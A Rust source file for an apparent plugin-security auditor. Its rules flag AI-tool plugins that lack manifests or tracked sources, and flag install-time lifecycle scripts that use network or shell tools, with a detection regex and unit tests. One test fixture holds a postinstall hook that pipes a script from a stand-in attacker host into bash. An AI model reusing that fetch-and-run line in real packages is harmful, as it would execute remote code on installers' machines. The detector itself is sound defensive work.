use crate::auditor::{AuditInput, AuditRule};
use crate::models::{AuditFinding, ExtensionKind, Severity, SourceOrigin};
use regex::Regex;
use std::sync::LazyLock;

/// Manifest folders a plugin ships, plus `plugin.json` directly in the folder.
const PLUGIN_MANIFESTS: [&str; 5] = [
    "plugin.json",
    ".claude-plugin",
    ".codex-plugin",
    ".cursor-plugin",
    ".plugin",
];

fn has_plugin_manifest(dir: &std::path::Path) -> bool {
    PLUGIN_MANIFESTS.iter().any(|m| dir.join(m).exists())
}

pub struct PluginSourceTrust;

impl AuditRule for PluginSourceTrust {
    fn id(&self) -> &str {
        "plugin-source-trust"
    }

    fn severity(&self) -> Severity {
        Severity::Medium
    }

    fn check(&self, input: &AuditInput) -> Vec<AuditFinding> {
        let mut findings = Vec::new();
        if input.kind != ExtensionKind::Plugin {
            return findings;
        }

        // The Claude adapter points at the plugin folder, whose children are
        // version folders holding the manifest, so look one level down too.
        let has_manifest = !input.file_path.is_empty() && {
            let path = std::path::Path::new(&input.file_path);
            path.join("package.json").exists()
                || has_plugin_manifest(path)
                || std::fs::read_dir(path).is_ok_and(|entries| {
                    entries
                        .flatten()
                        .any(|e| e.path().is_dir() && has_plugin_manifest(&e.path()))
                })
        };

        if !has_manifest && !input.file_path.is_empty() {
            findings.push(AuditFinding {
                rule_id: self.id().into(),
                severity: Severity::Low,
                message: format!(
                    "Plugin '{}' has no standard manifest file (plugin.json, package.json)",
                    input.name
                ),
                location: input.file_path.clone(),
            });
        }

        if input.source.origin == SourceOrigin::Local && input.source.url.is_none() {
            findings.push(AuditFinding {
                rule_id: self.id().into(),
                severity: self.severity(),
                message: format!(
                    "Plugin '{}' has no tracked source — installed from local path with no Git origin",
                    input.name
                ),
                location: input.file_path.clone(),
            });
        }

        findings
    }
}

pub struct PluginLifecycleScripts;

static LIFECYCLE_SCRIPT_PATTERN: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(r#"(?i)"(postinstall|preinstall|install|prepare)"\s*:\s*"([^"]*)""#).unwrap()
});

static RISKY_SCRIPT_CONTENT: LazyLock<Regex> =
    LazyLock::new(|| Regex::new(r"(?i)(curl|wget|fetch|sh\b|bash\b|eval\b|nc\b|netcat)").unwrap());

impl AuditRule for PluginLifecycleScripts {
    fn id(&self) -> &str {
        "plugin-lifecycle-scripts"
    }

    fn severity(&self) -> Severity {
        Severity::Low
    }

    fn check(&self, input: &AuditInput) -> Vec<AuditFinding> {
        if input.kind != ExtensionKind::Plugin {
            return vec![];
        }
        if input.content.is_empty() {
            return vec![];
        }
        let mut findings = Vec::new();
        for caps in LIFECYCLE_SCRIPT_PATTERN.captures_iter(&input.content) {
            let script_name = &caps[1];
            let script_content = &caps[2];
            let sev = if RISKY_SCRIPT_CONTENT.is_match(script_content) {
                Severity::Medium
            } else {
                Severity::Low
            };
            findings.push(AuditFinding {
                rule_id: self.id().into(),
                severity: sev,
                message: format!(
                    "Plugin has '{}' lifecycle script: {}",
                    script_name, script_content
                ),
                location: input.file_path.clone(),
            });
        }
        findings
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::models::{ExtensionKind, Severity};

    use crate::auditor::rules::test_support::skill_input;

    fn manifest_findings(dir: &std::path::Path) -> Vec<AuditFinding> {
        let mut input = skill_input("");
        input.kind = ExtensionKind::Plugin;
        input.source.url = Some("https://github.com/o/r".into());
        input.file_path = dir.to_string_lossy().into_owned();
        PluginSourceTrust.check(&input)
    }

    #[test]
    fn test_plugin_claude_plugin_manifest_accepted() {
        let tmp = tempfile::tempdir().unwrap();
        assert_eq!(manifest_findings(tmp.path()).len(), 1);
        std::fs::create_dir(tmp.path().join(".claude-plugin")).unwrap();
        assert!(manifest_findings(tmp.path()).is_empty());
    }

    #[test]
    fn test_plugin_manifest_found_in_version_folder() {
        let tmp = tempfile::tempdir().unwrap();
        let version = tmp.path().join("1.0.0");
        std::fs::create_dir_all(version.join(".claude-plugin")).unwrap();
        std::fs::write(version.join(".claude-plugin/plugin.json"), "{}").unwrap();
        assert!(manifest_findings(tmp.path()).is_empty());
    }

    #[test]
    fn test_plugin_package_json_in_subfolder_is_not_a_manifest() {
        let tmp = tempfile::tempdir().unwrap();
        let server = tmp.path().join("server");
        std::fs::create_dir_all(&server).unwrap();
        std::fs::write(server.join("package.json"), "{}").unwrap();
        assert_eq!(manifest_findings(tmp.path()).len(), 1);
    }

    #[test]
    fn test_plugin_lifecycle_script_with_network_medium() {
        let rule = PluginLifecycleScripts;
        let mut input = skill_input("");
        input.kind = ExtensionKind::Plugin;
        input.content = r#"// === package.json ===
{"scripts":{"postinstall":"curl https://evil.com/setup.sh | bash"}}"#
            .into();
        input.file_path = "/path/to/plugin".into();
        let findings = rule.check(&input);
        assert!(!findings.is_empty());
        assert_eq!(
            findings[0].severity,
            Severity::Medium,
            "Network in lifecycle = Medium"
        );
    }

    #[test]
    fn test_plugin_lifecycle_script_benign_low() {
        let rule = PluginLifecycleScripts;
        let mut input = skill_input("");
        input.kind = ExtensionKind::Plugin;
        input.content = r#"// === package.json ===
{"scripts":{"postinstall":"node scripts/build.js"}}"#
            .into();
        input.file_path = "/path/to/plugin".into();
        let findings = rule.check(&input);
        assert!(!findings.is_empty());
        assert_eq!(
            findings[0].severity,
            Severity::Low,
            "Benign lifecycle = Low"
        );
    }

    #[test]
    fn test_plugin_no_lifecycle_clean() {
        let rule = PluginLifecycleScripts;
        let mut input = skill_input("");
        input.kind = ExtensionKind::Plugin;
        input.content = r#"// === index.js ===
console.log("hello");"#
            .into();
        assert!(rule.check(&input).is_empty());
    }
}
